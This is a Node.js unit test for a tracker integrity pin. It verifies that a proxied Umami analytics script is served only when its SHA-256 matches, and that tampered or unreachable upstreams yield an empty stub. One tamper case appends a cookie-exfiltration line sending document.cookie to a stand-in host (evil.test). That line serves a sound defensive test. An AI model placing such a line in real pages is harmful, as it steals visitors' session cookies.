// Unit test for the Umami tracker integrity pin (src/lib/tracker-pin.ts, used by src/pages/v/s.js.ts).
// Bundles the endpoint with the site's own esbuild, replaces fetch, and calls GET in a fresh module per case:
//   node tests/test_tracker_pin.mjs [path/to/real-umami-3.5.1-script.js]
// Without an argument the real body is read from the running umami-app container (docker exec), else from the stats
// server. The test fails when the real body does not match the pin.
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { createRequire } from 'node:module';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';

const SITE = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const esbuild = createRequire(path.join(SITE, 'package.json'))('esbuild');
const dir = mkdtempSync(path.join(process.env.TMPDIR || tmpdir(), 'mb-pin-'));
const out = path.join(dir, 's.mjs');
const pinOut = path.join(dir, 'pin.mjs');
const opts = { bundle: true, format: 'esm', platform: 'node', target: 'node18', logLevel: 'error' };
await esbuild.build({ ...opts, entryPoints: [path.join(SITE, 'src/pages/v/s.js.ts')], outfile: out });
await esbuild.build({ ...opts, entryPoints: [path.join(SITE, 'src/lib/tracker-pin.ts')], outfile: pinOut });
const { UMAMI_SCRIPT_SHA256, sha256Hex } = await import(pathToFileURL(pinOut).href);

let real;
if (process.argv[2]) real = readFileSync(process.argv[2], 'utf8');
else {
	try {
		real = execFileSync('docker', ['exec', 'umami-app', 'cat', '/app/public/script.js'], { encoding: 'utf8' });
	} catch {
		real = await (await fetch('https://stats.musabaysan.nl/script.js')).text();
	}
}

let k = 0;
const load = async () => import(pathToFileURL(out).href + '?' + k++); // fresh module = empty memo
const STUB = '/* stats unavailable */';
const serve = async (upstream, mod) => {
	globalThis.fetch = async () => (typeof upstream === 'function' ? upstream() : upstream);
	const { GET } = mod ?? (await load());
	const res = await GET({});
	return { body: await res.text(), type: res.headers.get('content-type'), status: res.status, cache: res.headers.get('cache-control') };
};
const ok = (body) => new Response(body, { status: 200 });

let n = 0;
const t = async (name, fn) => {
	await fn();
	n++;
	console.log('ok', name);
};

await t('pin is the sha256 of the real Umami 3.5.1 script.js', async () => {
	assert.match(UMAMI_SCRIPT_SHA256, /^[0-9a-f]{64}$/);
	assert.equal(sha256Hex(real), UMAMI_SCRIPT_SHA256);
});

await t('match: the real 3.5.1 body is served byte for byte, as JavaScript, cached long', async () => {
	const r = await serve(ok(real));
	assert.equal(r.body, real);
	assert.equal(r.status, 200);
	assert.match(r.type, /javascript/);
	assert.match(r.cache, /s-maxage=86400/);
});

await t('mismatch: appended code gives the empty script', async () => {
	assert.equal((await serve(ok(real + ';fetch("https://evil.test/"+document.cookie)'))).body, STUB);
});

await t('mismatch: an edit that keeps /api/send gives the empty script', async () => {
	assert.equal((await serve(ok(real.replace('credentials:N', 'credentials:"include"')))).body, STUB);
});

await t('mismatch: one flipped byte gives the empty script, cached short', async () => {
	const i = Math.floor(real.length / 2);
	const flipped = real.slice(0, i) + (real[i] === 'a' ? 'b' : 'a') + real.slice(i + 1);
	const r = await serve(ok(flipped));
	assert.equal(r.body, STUB);
	assert.match(r.cache, /max-age=300/);
});

await t('upstream 502 or unreachable gives the empty script, never an error', async () => {
	assert.equal((await serve(new Response('bad gateway', { status: 502 }))).body, STUB);
	assert.equal((await serve(() => { throw new Error('ECONNREFUSED'); })).body, STUB);
	assert.equal((await serve(ok(''))).body, STUB);
});

await t('a cached good body is never replaced by a tampered one', async () => {
	const mod = await load();
	assert.equal((await serve(ok(real), mod)).body, real);
	assert.equal((await serve(ok(real + '//x'), mod)).body, real);
	// an hour later the memo is stale and the upstream is asked again: a tampered answer keeps the good body
	const now = Date.now;
	Date.now = () => now() + 2 * 3600_000;
	try {
		const r = await serve(ok(real + '//x'), mod);
		assert.equal(r.body, real);
		assert.match(r.cache, /max-age=300/);
		assert.equal((await serve(() => { throw new Error('down'); }, mod)).body, real);
	} finally {
		Date.now = now;
	}
});

rmSync(dir, { recursive: true, force: true });
console.log(`\n${n} tests passed`);
